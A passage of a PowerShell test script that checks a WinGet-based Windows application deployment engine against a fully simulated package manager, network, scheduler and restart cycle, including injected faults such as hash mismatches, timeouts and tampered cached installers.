#Requires -Version 5.1
<#
    Scenario tests for ApplicationEngine.ps1 and WinGetBootstrap.ps1 against a simulated WinGet,
    network, Task Scheduler and restart. Both scripts are dot-sourced (which only defines their
    functions) and every adapter that touches the system is replaced. Nothing is installed,
    registered or restarted.

    Run: powershell.exe -NoProfile -ExecutionPolicy Bypass -File tests\powershell\Applications.Tests.ps1 [-ResultOut <dir>]
    -ResultOut copies the result.json of several scenarios there (validated against the schema by Vitest).
#>
param([string] $ResultOut = '')

$ErrorActionPreference = 'Stop'
$scripts = Join-Path $PSScriptRoot '..\..\src\engine\applications\scripts'
. (Join-Path $scripts 'ApplicationEngine.ps1')
. (Join-Path $scripts 'WinGetBootstrap.ps1')
# Phase 6: the settings restore library the engine loads next to itself in a deployment.
. (Join-Path $PSScriptRoot '..\..\src\engine\migration\scripts\WdbMigration.ps1') -Mode Library

$script:Failures = 0
$script:Passed = 0

function Assert-Equal($Actual, $Expected, [string] $Message) {
    if ("$Actual" -ne "$Expected") { throw "ASSERT: $Message. Expected <$Expected>, got <$Actual>." }
}
function Assert-True($Value, [string] $Message) { if (-not $Value) { throw "ASSERT: $Message" } }
function Assert-False($Value, [string] $Message) { if ($Value) { throw "ASSERT (expected false): $Message" } }

# ------------------------------------------------------------------------------------------------
# Simulated machine
# ------------------------------------------------------------------------------------------------

function New-SimPackage {
    param([string] $Id, [string] $Behavior = 'ok', [string] $Source = 'winget', [string] $Interaction = 'unknown', [string[]] $After = @(), [string] $Method = '', [hashtable] $Portable = $null)
    @{ Id = $Id; Source = $Source; Behavior = $Behavior; Interaction = $Interaction; After = $After; Installed = ($Behavior -eq 'installed'); InstallCalls = 0; ListCalls = 0; ShowCalls = 0; Args = @()
       Method = $Method; Portable = $Portable }
}

function Reset-Sim {
    param([object[]] $Packages = @(), [bool] $Online = $true)
    $script:Sim = @{
        Now = [DateTime]::new(2026, 10, 19, 14, 0, 0, [DateTimeKind]::Utc)
        Packages = @($Packages); Boots = 0; Online = $Online; RebootPending = $false; RebootRequested = $false
        IsSystem = $false; Events = @(); TaskRemoved = $false; LockPolls = 0; WuTask = $false
        WinGetHealthy = $true; WinGetVersion = '1.29.250'; RegisterFixes = $true; RegisterCalls = 0; RegisterThrows = $false
        Offline = $null; SignatureValid = $true; OfflineInstalls = 0; OfflineFixes = $true; OnlineRepairs = 0; OnlineFixes = $true
        Hashes = @{}; Executed = @(); ExecExit = 0
        PortableRoot = (Join-Path ([IO.Path]::GetTempPath()) ("wda-test-portable-" + [Guid]::NewGuid().ToString('N')))
        ShortcutFolder = (Join-Path ([IO.Path]::GetTempPath()) ("wda-test-startmenu-" + [Guid]::NewGuid().ToString('N')))
        Shortcuts = @{}; Order = @()
        # Phase 5 fault injection
        Diagnoses = @(); SourceDown = @(); Random = 0.5; Waits = @(); OnlineAt = $null
        # Engine 1.5.0: source refreshes, installations without elevation and their result
        SourceUpdates = New-Object System.Collections.Generic.List[string]; UserInstalls = New-Object System.Collections.Generic.List[string]; UserInstallResult = $null
        # Engine 1.6.0: the deployment user, uninstall records, AppX, files, registry values and WinGet's download folder
        User = @{ Name = 'TEST\Alex'; Sid = 'S-1-5-21-1000-2000-3000-1001'; ProfilePath = 'C:\Users\Alex'; HiveLoaded = $true; IsEngineAccount = $true }
        Uninstall = @{ Machine64 = @(); Machine32 = @(); User = @() }; UnreadableHives = @(); AppxRegistered = @(); AppxProvisioned = @(); Files = @{}; Registry = @{}
        Probes = New-Object System.Collections.Generic.List[string]
        WinGetTemp = (Join-Path ([IO.Path]::GetTempPath()) ("wda-test-wingettemp-" + [Guid]::NewGuid().ToString('N')))
        # Engine 1.8.0: simulated "winget download", disk space, the installed-package index and installers run from the cache.
        InstalledIndex = $null; Downloads = New-Object System.Collections.Generic.List[object]; ActiveDownloads = 0; MaxActiveDownloads = 0
        StoppedDownloads = 0; CacheInstalls = 0; StageMismatch = @(); Installing = 0; MaxInstalling = 0
        FreeBaseGB = 500.0; DownloadGB = 0.0; MaxCacheDirs = 0; InstallCheck = $null; Tamper = @(); HashCalls = @{}
    }
}

<# Files WinGet would extract for a portable package: <root>\<Id>_<source id>\... #>
function New-SimPortableFiles {
    param([hashtable] $S, [string[]] $Files = @())
    $dir = Join-Path $script:Sim.PortableRoot "$($S.Id)_Microsoft.Winget.Source_8wekyb3d8bbwe"
    if (-not $Files.Count) { $Files = @($S.PortableFiles) }
    foreach ($rel in $Files) {
        $p = Join-Path $dir $rel
        New-Item -ItemType Directory -Path (Split-Path -Parent $p) -Force | Out-Null
        [IO.File]::WriteAllText($p, 'MZ')
    }
}

function Get-SimPackage { param([hashtable] $P) $script:Sim.Packages | Where-Object { $_.Id -eq $P.packageIdentifier -and $_.Source -eq $P.source } | Select-Object -First 1 }

# Engine adapters
function Get-WdaNow { $script:Sim.Now }
function Wait-Wda { param([int] $Seconds) $script:Sim.Waits += $Seconds; $script:Sim.Now = $script:Sim.Now.AddSeconds($Seconds); Update-SimLateEvidence }
# Engine 1.11.0: per-user evidence that is registered some time after the installer exited.
function Update-SimLateEvidence { foreach ($s in @($script:Sim.Packages)) { if ($s.ContainsKey('LateEvidenceAt') -and $script:Sim.Now -ge $s.LateEvidenceAt) { $s.Remove('LateEvidenceAt'); Add-SimEvidence $s } } }
function Get-WdaContext { @{ User = 'TEST\Alex'; IsSystem = $script:Sim.IsSystem; IsElevated = $true } }
function Update-SimNetwork { if ($script:Sim.OnlineAt -and $script:Sim.Now -ge $script:Sim.OnlineAt) { $script:Sim.Online = $true; $script:Sim.OnlineAt = $null } }
function Test-WdaNetwork { Update-SimNetwork; $script:Sim.Online }
# Phase 5: the network diagnosis and the jitter source are simulated too (no live network is used).
function Get-WdaNetworkDiagnosis {
    param([string] $Source = 'winget')
    $script:Sim.Diagnoses += $Source
    Update-SimNetwork
    if (-not $script:Sim.Online) { return @{ Level = 'InternetUnavailable'; Detail = 'simulated: offline' } }
    if ($script:Sim.SourceDown -contains $Source) { return @{ Level = 'SourceUnavailable'; Detail = "simulated: $Source down" } }
    @{ Level = 'Online'; Detail = 'simulated' }
}
function Get-WdaRandom { $script:Sim.Random }
function Test-WdaRebootPending { $script:Sim.RebootPending }
function Invoke-WdaReboot { param([int] $WarningSeconds, [string] $Reason) $script:Sim.RebootRequested = $true }
function Test-WdaUpdateTask { param([hashtable] $WU) $script:Sim.WuTask }
function Unregister-WdaTask { param([hashtable] $Config) $script:Sim.TaskRemoved = $true }
function Write-WdaEvent { param([int] $EventId, [string] $Message, [string] $EntryType = 'Information') $script:Sim.Events += $EventId }
function Get-WdbBootTime { "boot-$($script:Sim.Boots)" }
function Wait-WdbLockPoll { $script:Sim.LockPolls++ }
function Get-WdaFileHash {
    param([string] $Path)
    $leaf = Split-Path $Path -Leaf
    # Engine 1.8.0: a cached installer replaced after its download was verified (the second hash differs).
    if ($script:Sim.ContainsKey('Tamper') -and @($script:Sim.Tamper | Where-Object { $leaf -like "$_*" }).Count) {
        $script:Sim.HashCalls[$leaf] = [int] $script:Sim.HashCalls[$leaf] + 1
        if ($script:Sim.HashCalls[$leaf] -gt 1) { return ('0' * 64) }
    }
    $script:Sim.Hashes[$leaf]
}
function Test-WdaSignature { param([string] $Path) $script:Sim.SignatureValid }
# Engine 1.9.0: the publisher signature of a downloaded installer (recorded only).
function Get-WdaInstallerSignature { param([string] $Path) $(if ($script:Sim.ContainsKey('InstallerSignature') -and $script:Sim.InstallerSignature) { $script:Sim.InstallerSignature } else { @{ status = 'NotSigned'; signer = '' } }) }
function Start-WdaInstaller { param([string] $Path, [string] $Type, [string[]] $Arguments, [int] $TimeoutMinutes) $script:Sim.Executed += , @((Split-Path $Path -Leaf), $Arguments); $script:Sim.ExecExit }

function Get-WdaPortableRoots { @($script:Sim.PortableRoot) }
function Get-WdaShortcutFolder { $script:Sim.ShortcutFolder }
function New-WdaShortcutFile { param([string] $Path, [string] $Target) $script:Sim.Shortcuts[$Path] = $Target; [IO.File]::WriteAllText($Path, $Target) }

function Test-WdaInstalled {
    param([hashtable] $P, [string] $LogFile = '')
    $s = Get-SimPackage $P
    if (-not $s) { return $false }
    $s.ListCalls++
    [bool] $s.Installed
}

function Test-WdaAvailable {
    param([hashtable] $P, [string] $LogFile = '')
    $s = Get-SimPackage $P
    if (-not $s) { return 'NotFound' }
    $s.ShowCalls++
    if ($script:Sim.ContainsKey('ShowHook') -and $script:Sim.ShowHook) { & $script:Sim.ShowHook }
    if ($s.Behavior -eq 'notfound') { return 'NotFound' }
    'Available'
}

function Install-WdaPackage {
    param([hashtable] $P, [int] $TimeoutMinutes, [string] $LogFile = '')
    $s = Get-SimPackage $P
    Enter-SimInstall
    if ($script:Sim.InstallCheck) { & $script:Sim.InstallCheck $s }
    # Engine 1.8.0: an installation that takes time (the runtime budget counts it).
    if ($s.ContainsKey('Minutes')) { $script:Sim.Now = $script:Sim.Now.AddMinutes([double] $s.Minutes) }
    # Engine 1.8.0: WinGet's own reuse of an installer downloaded separately (DownloadFlow.cpp
    # CheckForExistingInstaller): %TEMP%\WinGet\<Id>.<Version>\<sha256>, taken when its hash matches.
    # StageMismatch: the source now resolves another version, so WinGet looks elsewhere and downloads.
    Use-SimStagedInstaller $s
    try { Install-SimPackageOnline $s $P } finally { Exit-SimInstall }
}

function Use-SimStagedInstaller {
    param([hashtable] $S)
    if (-not $S.ContainsKey('Download') -and -not $S.ContainsKey('Staged')) { return }
    $spec = Get-SimDownloadSpec $S
    $file = Join-Path $script:Sim.WinGetTemp ("{0}.{1}\{2}" -f $S.Id, $spec.Version, ('AB' * 32).ToLowerInvariant())
    $S.Reused = $false
    if ($script:Sim.StageMismatch -contains $S.Id -or -not (Test-Path -LiteralPath $file)) { return }
    # WinGet verifies it (the simulated hash always matches here) and takes it: renamed, then installed.
    Remove-Item -LiteralPath $file -Force
    $S.Reused = $true
    $S.ReuseCount = [int] $S['ReuseCount'] + 1
    $script:Sim.CacheInstalls++
}

<# Engine 1.8.0: installations never overlap (online and from the cache). #>
function Enter-SimInstall { $script:Sim.Installing++; if ($script:Sim.Installing -gt $script:Sim.MaxInstalling) { $script:Sim.MaxInstalling = $script:Sim.Installing } }
function Exit-SimInstall { $script:Sim.Installing-- }

function Install-SimPackageOnline {
    param([hashtable] $s, [hashtable] $P)
    $s.InstallCalls++
    $script:Sim.Order += $s.Id
    $s.Args = Get-WdaArguments 'install' $P
    if (-not $s.ContainsKey('AllArgs')) { $s.AllArgs = @() }
    $s.AllArgs += , @($s.Args)
    $code = 0
    switch ($s.Behavior) {
        'ok'            { $s.Installed = $true; Add-SimEvidence $s; if ($s.Method -eq 'portable') { New-SimPortableFiles $s } }
        # Engine 1.6.0: installed with evidence, but WinGet's own record does not show it (winget list: no).
        'ok-unlisted'   { Add-SimEvidence $s }
        # Engine 1.11.0: per-user registration that appears LateSeconds after the installer exited.
        'ok-late'       { $s.LateEvidenceAt = $script:Sim.Now.AddSeconds([int] $s.LateSeconds) }
        # Engine 1.11.0: the version of the verified download has left the source (a pinned install finds nothing).
        'version-gone'  { if (@($s.Args) -contains '--version') { $code = 0x8A150014 } else { $s.Installed = $true; Add-SimEvidence $s } }
        'fail'          { $code = 0x8A150008 }
        'fail-once'     { if ($s.InstallCalls -ge 2) { $s.Installed = $true } else { $code = 0x8A150008 } }
        'hash'          { return @{ ExitCode = [int] 0x8A150011; TimedOut = $false; Output = (Get-SimHashOutput $s) } }
        # Engine 1.5.0: the manifest catches up with the publisher's installer once the source is refreshed.
        'hash-once'     { if ($script:Sim.SourceUpdates.Count -ge 1) { $s.Installed = $true } else { return @{ ExitCode = [int] 0x8A150011; TimedOut = $false; Output = (Get-SimHashOutput $s) } } }
        # The package's manifest forbids an elevated installation (INSTALLER_PROHIBITS_ELEVATION).
        'no-elevation'  { $code = 0x8A150056 }
        'cancel'        { $code = 0x8A15010C }
        'reboot-finish' { $s.Installed = $false; $s.InstalledAfterBoot = $script:Sim.Boots + 1; $code = 0x8A150109 }
        'reboot-now'    { if ($script:Sim.Boots -ge 1) { $s.Installed = $true } else { $code = 0x8A15010A } }
        'initiated'     { $s.InstalledAfterBoot = $script:Sim.Boots + 1; $code = 0x8A15010B }
        'timeout'       { return @{ ExitCode = $null; TimedOut = $true; Output = '' } }
        'crash'         { if ($s.InstallCalls -eq 1) { $s.Installed = $true; throw 'Simulated engine crash during installation' } else { $s.Installed = $true } }
        # Phase 5 fault injection
        'fail-twice'    { if ($s.InstallCalls -ge 3) { $s.Installed = $true } else { $code = 0x8A150008 } }
        'timeout-once'  { if ($s.InstallCalls -ge 2) { $s.Installed = $true } else { return @{ ExitCode = $null; TimedOut = $true; Output = '' } } }
        'net-drop'      { if ($s.InstallCalls -eq 1) { $script:Sim.Online = $false; $script:Sim.OnlineAt = $script:Sim.Now.AddMinutes(90); $code = 0x8A150107 } else { $s.Installed = $true } }
        'store-down'    { if ($script:Sim.SourceDown -contains $s.Source) { $code = 0x8A150045 } else { $s.Installed = $true } }
        'unknown-once'  { if ($s.InstallCalls -ge 2) { $s.Installed = $true } else { $code = 0x80070005 } }
        'fail-but-installed' { $s.Installed = $true; $code = 0x8A150008 }
        'false-success' { $code = 0 }
        # Engine 1.6.0: a given WinGet result code; evidence that appears only after the next restart.
        'code'          { $code = [int] $s.Code }
        'ok-after-boot' { $s.EvidenceAfterBoot = $script:Sim.Boots + 1 }
        'locked-once'   { if ($s.InstallCalls -ge 2) { $s.Installed = $true } else { $code = 0x8A150102 } }
        # Engine 1.4.0: the package's own installer fails (WinGet: SHELLEXEC_INSTALL_FAILED, with the installer's code in its output).
        'installer-fail' { return @{ ExitCode = [int] 0x8A150006; TimedOut = $false; Output = "Starting package install...`r`nInstaller failed with exit code: 1603`r`n" } }
    }
    @{ ExitCode = [int] $code; TimedOut = $false; Output = '' }
}

function Get-SimHashOutput { param([hashtable] $S) "Found App $($S.Id) [$($S.Id)] Version 1.2.3`r`nThis application is licensed to you by its owner.`r`nDownloading https://example.invalid/setup.exe`r`nInstaller hash does not match; this cannot be overridden when running as admin`r`n" }
function Update-WdaSource { param([string] $Source, [string] $LogFile = '') $script:Sim.SourceUpdates.Add($Source) }

# Engine 1.6.0: every verification probe is simulated (no registry, AppX, file or profile access).
function Get-WdaDeploymentUser {
    $u = $script:Sim.User
    @{ Name = $u.Name; Sid = $u.Sid; ProfilePath = $u.ProfilePath; LocalAppData = $(if ($u.ProfilePath) { "$($u.ProfilePath)\AppData\Local" } else { '' }); AppData = $(if ($u.ProfilePath) { "$($u.ProfilePath)\AppData\Roaming" } else { '' })
       HiveLoaded = [bool] $u.HiveLoaded; IsEngineAccount = [bool] $u.IsEngineAccount }
}
function Get-WdaMachineRoots { @{ ProgramFiles = 'C:\Program Files'; 'ProgramFiles(x86)' = 'C:\Program Files (x86)'; ProgramData = 'C:\ProgramData' } }
function Get-WdaUninstallEntries {
    param([string] $Hive, [string] $Sid = '')
    $script:Sim.Probes.Add("uninstall:$Hive")
    if ($script:Sim.UnreadableHives -contains $Hive) { return $null }
    if ($Hive -eq 'User' -and (-not $script:Sim.User.HiveLoaded -or $Sid -ne $script:Sim.User.Sid)) { return $null }
    , @($script:Sim.Uninstall[$Hive] | Where-Object { $_ })
}
function Get-WdaAppxRegistered { param([string] $Name, [hashtable] $User) $script:Sim.Probes.Add("appx:$Name"); if (-not $User.Sid) { return $null }; , @($script:Sim.AppxRegistered | Where-Object { $_.Name -eq $Name }) }
function Get-WdaAppxProvisioned { param([string] $Name) $script:Sim.Probes.Add("provisioned:$Name"); , @($script:Sim.AppxProvisioned | Where-Object { $_.Name -eq $Name }) }
function Get-WdaFileEvidence { param([string] $Path) Update-SimLateEvidence; $script:Sim.Probes.Add("file:$Path"); if ($script:Sim.Files.ContainsKey($Path)) { @{ Path = $Path; Version = $script:Sim.Files[$Path] } } else { $null } }
function Get-WdaRegistryValue {
    param([string] $Key, [string] $Name, [string] $View = '64')
    $script:Sim.Probes.Add("registry:$View`:$Key\$Name")
    $k = "$View|$Key|$Name"
    if ($script:Sim.Registry.ContainsKey($k)) { return @{ Found = $true; Value = $script:Sim.Registry[$k] } }
    @{ Found = $false; Value = $null }
}
function Get-WdaWinGetTempRoot { $script:Sim.WinGetTemp }
<# What a successful installation leaves behind (evidence), per simulated package. #>
function Add-SimEvidence {
    param([hashtable] $S)
    if (-not $S.ContainsKey('Leaves')) { return }
    foreach ($x in @($S.Leaves)) {
        switch ($x.Kind) {
            'uninstall' { $script:Sim.Uninstall[$x.Hive] = @(@($script:Sim.Uninstall[$x.Hive]) + @(@{ DisplayName = $x.Name; DisplayVersion = $x.Version }) | Where-Object { $_ }) }
            'file' { $script:Sim.Files[$x.Path] = $x.Version }
            'registry' { $script:Sim.Registry["$($x.View)|$($x.Key)|$($x.Name)"] = $x.Value }
            'appx' { $script:Sim.AppxRegistered = @(@($script:Sim.AppxRegistered) + @(@{ Name = $x.Name; Version = $x.Version }) | Where-Object { $_ }) }
        }
    }
}
function Install-WdaPackageAsUser {
    param([hashtable] $P, [int] $TimeoutMinutes, [string] $LogFile = '')
    $s = Get-SimPackage $P
    $script:Sim.UserInstalls.Add($s.Id)
    foreach ($t in (Get-WdaArguments 'install' $P)) { if ($t -cnotmatch $script:SafeToken) { throw "unsafe $t" } }
    if ($script:Sim.UserInstallResult) { return $script:Sim.UserInstallResult }
    $s.Installed = $true
    @{ ExitCode = 0; TimedOut = $false; Output = ''; Error = '' }
}

# ------------------------------------------------------------------------------------------------
# Engine 1.8.0: simulated "winget download" (writes a small installer and WinGet's merged manifest
# into the requested folder when it "finishes"), disk space and installers run from the cache.
# Nothing is downloaded and nothing is run.
# ------------------------------------------------------------------------------------------------

function Get-WdaInstalledIndex { param([hashtable] $Paths) $script:Sim.InstalledIndex }

<# A package's download behaviour: Type, Seconds (until it finishes), Exit (winget download's code), Switches, Deps, Version. #>
function Get-SimDownloadSpec {
    param([hashtable] $S)
    $d = @{ Type = 'wix'; Seconds = 0; Exit = 0; Switches = $null; Deps = $false; Version = '1.2.3'; Url = ''; ManifestSha = '' }
    if ($S.ContainsKey('Download') -and $S.Download) { foreach ($k in $S.Download.Keys) { $d[$k] = $S.Download[$k] } }
    $d
}

function New-SimManifest {
    param([string] $Id, [hashtable] $Spec, [string] $Sha)
    $l = New-Object System.Collections.Generic.List[string]
    $l.Add("PackageIdentifier: $Id"); $l.Add("PackageVersion: $($Spec.Version)"); $l.Add('Installers:'); $l.Add('- Architecture: x64')
    $l.Add("  InstallerType: $($Spec.Type)"); $l.Add("  InstallerSha256: $Sha"); $l.Add('  Scope: machine')
    if ($Spec.Url) { $l.Add("  InstallerUrl: $($Spec.Url)") }
    if ($Spec.Switches) { $l.Add('  InstallerSwitches:'); foreach ($k in $Spec.Switches.Keys) { $l.Add("    ${k}: $($Spec.Switches[$k])") } }
    if ($Spec.Deps) { $l.Add('  Dependencies:'); $l.Add('    PackageDependencies:'); $l.Add('    - PackageIdentifier: Microsoft.UI.Xaml.2.8') }
    $l.Add('ManifestVersion: 1.28.0'); $l.Add('ManifestType: merged')
    ($l -join "`n") + "`n"
}

function Get-SimCacheDirCount {
    param([string] $Dir)
    if (-not (Test-Path -LiteralPath $Dir)) { return 0 }
    @(Get-ChildItem -LiteralPath $Dir -Directory -Force).Count
}

function Start-WdaDownloadProcess {
    param([string[]] $Arguments, [string] $LogFile = '')
    foreach ($t in $Arguments) { if ($t -cnotmatch $script:SafeToken -and $t -cnotmatch $script:SafePath) { throw "unsafe $t" } }
    $id = $Arguments[[Array]::IndexOf($Arguments, '--id') + 1]
    $src = $Arguments[[Array]::IndexOf($Arguments, '--source') + 1]
    $dir = $Arguments[[Array]::IndexOf($Arguments, '--download-directory') + 1]
    $s = $script:Sim.Packages | Where-Object { $_.Id -eq $id -and $_.Source -eq $src } | Select-Object -First 1
    $spec = Get-SimDownloadSpec $s
    # WinGet creates the folder as it starts writing into it.
    New-Item -ItemType Directory -Path $dir -Force | Out-Null
    $script:Sim.ActiveDownloads++
    if ($script:Sim.ActiveDownloads -gt $script:Sim.MaxActiveDownloads) { $script:Sim.MaxActiveDownloads = $script:Sim.ActiveDownloads }
    $cache = Split-Path -Parent $dir
    $n = Get-SimCacheDirCount $cache
    if ($n -gt $script:Sim.MaxCacheDirs) { $script:Sim.MaxCacheDirs = $n }
    $script:Sim.Downloads.Add(@{ Id = $id; Arguments = @($Arguments) })
    @{ Id = $id; Dir = $dir; Spec = $spec; Ready = $script:Sim.Now.AddSeconds([int] $spec.Seconds); Done = $false }
}

function Get-WdaDownloadProcessResult {
    param([hashtable] $Handle)
    if ($script:Sim.Now -lt $Handle.Ready) { return $null }
    if (-not $Handle.Done) {
        $Handle.Done = $true
        $script:Sim.ActiveDownloads--
        if ([int] $Handle.Spec.Exit -eq 0) {
            $ext = $(if ($Handle.Spec.Type -in 'msi', 'wix') { 'msi' } else { 'exe' })
            $base = "$($Handle.Id)_$($Handle.Spec.Version)_Machine_X64_$($Handle.Spec.Type)_en-US"
            $sha = 'AB' * 32
            [IO.File]::WriteAllText((Join-Path $Handle.Dir "$base.$ext"), 'MZ simulated installer')
            # Engine 1.9.0: ManifestSha simulates a manifest whose hash the downloaded file does not have.
            [IO.File]::WriteAllText((Join-Path $Handle.Dir "$base.yaml"), (New-SimManifest $Handle.Id $Handle.Spec $(if ($Handle.Spec.ManifestSha) { $Handle.Spec.ManifestSha } else { $sha })))
            $script:Sim.Hashes["$base.$ext"] = $sha
        }
    }
    @{ ExitCode = [int] $Handle.Spec.Exit; Output = 'Successfully verified installer hash' }
}

function Stop-WdaDownloadProcess { param([hashtable] $Handle) if (-not $Handle.Done) { $Handle.Done = $true; $script:Sim.ActiveDownloads--; $script:Sim.StoppedDownloads++ } }

<# Free space on the cache drive: a base, less DownloadGB for every folder in the cache (verified or partial). #>
function Get-WdaFreeBytes {
    param([string] $Path)
    [int64] (([double] $script:Sim.FreeBaseGB - [double] $script:Sim.DownloadGB * (Get-SimCacheDirCount $Path)) * 1GB)
}

# Bootstrap adapters
function Get-WgbContext { @{ User = 'TEST\Alex'; IsSystem = $script:Sim.IsSystem; IsElevated = $true; Build = 26100 } }
function Find-WgbWinGet { if ($script:Sim.WinGetHealthy) { 'C:\Users\Alex\AppData\Local\Microsoft\WindowsApps\winget.exe' } else { $null } }
function Invoke-WgbWinGetCommand {
    param([string] $Path, [string[]] $Arguments)
    if ($Arguments[0] -eq '--version') { return @{ ExitCode = 0; Output = "v$($script:Sim.WinGetVersion)" } }
    @{ ExitCode = 0; Output = "Name    Argument`r`n-----------------`r`nmsstore https://storeedgefd.dsx.mp.microsoft.com/v9.0`r`nwinget  https://cdn.winget.microsoft.com/cache`r`n" }
}
function Get-WgbAppInstaller { @{ Installed = $script:Sim.WinGetHealthy; Version = '1.29.250.0' } }
function Register-WgbAppInstaller { $script:Sim.RegisterCalls++; if ($script:Sim.RegisterThrows) { throw 'Simulated registration failure' }; if ($script:Sim.RegisterFixes) { $script:Sim.WinGetHealthy = $true } }
function Find-WgbOfflinePackages { param([string] $Directory) $script:Sim.Offline }
function Test-WgbSignature { param([string] $Path) $script:Sim.SignatureValid }
function Install-WgbOfflinePackage { param([string] $Bundle, [string[]] $Dependencies) $script:Sim.OfflineInstalls++; if ($script:Sim.OfflineFixes) { $script:Sim.WinGetHealthy = $true } }
function Invoke-WgbOnlineRepair { param([bool] $AllUsers) $script:Sim.OnlineRepairs++; if ($script:Sim.OnlineFixes) { $script:Sim.WinGetHealthy = $true } }
function Wait-Wgb { param([int] $Seconds) $script:Sim.Now = $script:Sim.Now.AddSeconds($Seconds) }

# ------------------------------------------------------------------------------------------------
# Configuration and runner
# ------------------------------------------------------------------------------------------------

function New-AppTestConfig {
    param([object[]] $Packages = @(), [hashtable] $Overrides = @{}, [object[]] $Additional = @(), [object[]] $Unresolved = @(), [object[]] $NativeOnly = @())
    $root = Join-Path ([IO.Path]::GetTempPath()) ("wda-test-" + [Guid]::NewGuid().ToString('N'))
    $cfgDir = Join-Path $root 'config'
    New-Item -ItemType Directory -Path $cfgDir -Force | Out-Null
    $c = [ordered]@{
        schemaVersion = 1; engineVersion = '1.0.0'; dataRoot = $root; taskPath = '\WdbTest\'; taskName = 'Applications'
        mutexName = "Local\wda-test-$([Guid]::NewGuid().ToString('N'))"; packagesFile = 'winget-packages.json'
        coordination = @{ policy = 'updatesFirst'; windowsUpdate = @{ enabled = $false; stateFile = (Join-Path $root 'Updates\state.json'); resultFile = (Join-Path $root 'Updates\result.json'); taskPath = '\WdbTest\'; taskName = 'WindowsUpdate' } }
        restartPolicy = 'whenRequired'; registerAppInstaller = $true; onlineRepair = $false; minimumWinGetVersion = '1.6.0'
        maxReboots = 3; maxAttemptsPerPackage = 2; packageTimeoutMinutes = 30; networkWaitMinutes = 15; maxRuntimeHours = 4
        waitForUpdatesHours = 8; gatePollMinutes = 5; lockWaitMinutes = 1; maxErrors = 5; rebootWarningSeconds = 60; retryDelaySeconds = 30
        packages = @($Packages | ForEach-Object {
            $e = @{ key = "$($_.Source):$($_.Id.ToLowerInvariant())"; packageIdentifier = $_.Id; source = $_.Source; displayName = "App $($_.Id)"; version = ''; scope = ''; interaction = $_.Interaction; after = @($_.After) }
            # Engine 1.1.0 fields only when a scenario sets them (configs written for 1.0.0 have none).
            if ($_.Method) { $e.method = $_.Method }
            if ($_.Method -eq 'portable') { $e.scope = 'machine' }
            if ($_.Portable) { $e.portable = $_.Portable }
            # Engine 1.6.0: the catalog's verify block, when a scenario sets one.
            if ($_.ContainsKey('Verify') -and $_.Verify) { $e.verify = $_.Verify }
            $e
        })
        unresolved = @($Unresolved); additionalSoftware = @($Additional)
        # Engine 1.8.0: the scenarios written before download-first install online, as before; the download-first scenarios turn it on.
        downloadFirst = @{ enabled = $false }
    }
    foreach ($k in $Overrides.Keys) { $c[$k] = $Overrides[$k] }
    $bySource = @{}
    foreach ($p in @($Packages) + @($NativeOnly)) { if (-not $bySource.ContainsKey($p.Source)) { $bySource[$p.Source] = @() }; $bySource[$p.Source] += @{ PackageIdentifier = $p.Id } }
    $details = @{ winget = @{ Name = 'winget'; Identifier = 'Microsoft.Winget.Source_8wekyb3d8bbwe'; Argument = 'https://cdn.winget.microsoft.com/cache'; Type = 'Microsoft.PreIndexed.Package' }
                  msstore = @{ Name = 'msstore'; Identifier = 'StoreEdgeFD'; Argument = 'https://storeedgefd.dsx.mp.microsoft.com/v9.0'; Type = 'Microsoft.Rest' } }
    $native = @{ '$schema' = 'https://aka.ms/winget-packages.schema.2.0.json'; Sources = @($bySource.Keys | ForEach-Object { @{ Packages = @($bySource[$_]); SourceDetails = $details[$_] } }) }
    [IO.File]::WriteAllText((Join-Path $cfgDir 'winget-packages.json'), ($native | ConvertTo-Json -Depth 10))
    [IO.File]::WriteAllText((Join-Path $cfgDir 'applications-config.json'), ($c | ConvertTo-Json -Depth 10))
    Get-WdaConfig (Join-Path $cfgDir 'applications-config.json')
}

<# Runs the engine like the scheduled task: at each sign-in and hourly, until it is final. #>
function Invoke-Logons {
    param([hashtable] $Config, [int] $Max = 30)
    $outcomes = @()
    for ($i = 0; $i -lt $Max; $i++) {
        $script:Sim.RebootRequested = $false
        $o = Invoke-WdaMain $Config
        $outcomes += $o
        if ($o -eq 'Rebooting') {
            $script:Sim.Boots++
            $script:Sim.RebootPending = $false
            foreach ($p in $script:Sim.Packages) { if ($p.ContainsKey('InstalledAfterBoot') -and $script:Sim.Boots -ge $p.InstalledAfterBoot) { $p.Installed = $true } }
            foreach ($p in $script:Sim.Packages) { if ($p.ContainsKey('EvidenceAfterBoot') -and $script:Sim.Boots -ge $p.EvidenceAfterBoot) { $p.Remove('EvidenceAfterBoot'); Add-SimEvidence $p } }
            $script:Sim.Now = $script:Sim.Now.AddMinutes(5)
            continue
        }
        if ($o -like 'Finished:*' -or $o -eq 'AlreadyFinished' -or $o -eq 'AlreadyRunning') { break }
        $script:Sim.Now = $script:Sim.Now.AddHours(1)
    }
    , $outcomes
}

function Get-Result { param([hashtable] $Config) Get-Content -LiteralPath (Join-Path $Config.dataRoot 'Applications\result.json') -Raw | ConvertFrom-Json }
function Get-Pkg { param($Result, [string] $Id) $Result.packages | Where-Object { $_.packageIdentifier -eq $Id } }
function Test-Marker { param([hashtable] $Config) Test-Path -LiteralPath (Join-Path $Config.dataRoot 'state\applications.done') }
function Save-Result {
    param([hashtable] $Config, [string] $Name)
    if ($ResultOut) { Copy-Item -LiteralPath (Join-Path $Config.dataRoot 'Applications\result.json') -Destination (Join-Path $ResultOut "$Name.json") -Force }
}

<# Holds a mutex in another process and returns once it is really held (no fixed sleep, so a busy machine cannot race it). #>
function Start-MutexHolder {
    param([string] $Name, [int] $Seconds = 30)
    $flag = Join-Path ([IO.Path]::GetTempPath()) ("wda-held-" + [Guid]::NewGuid().ToString('N'))
    $job = Start-Job -ArgumentList $Name, $flag, $Seconds -ScriptBlock {
        param($name, $flag, $s)
        $m = New-Object System.Threading.Mutex($false, $name)
        [void] $m.WaitOne()
        [IO.File]::WriteAllText($flag, 'held')
        Start-Sleep -Seconds $s
        $m.ReleaseMutex()
    }
    for ($i = 0; $i -lt 600 -and -not (Test-Path -LiteralPath $flag); $i++) { Start-Sleep -Milliseconds 100 }
    if (-not (Test-Path -LiteralPath $flag)) { $job | Stop-Job -PassThru | Remove-Job -Force; throw 'the mutex holder did not start within 60 s' }
    Remove-Item -LiteralPath $flag -Force
    return $job
}

$tests = [ordered]@{}

# ------------------------------------------------------------------------------------------------
# Engine
# ------------------------------------------------------------------------------------------------

$tests['installs every package in order with explicit id, exact match and source: Succeeded'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage '7zip.7zip'), (New-SimPackage '9MSPC6MP8FM4' -Source msstore))
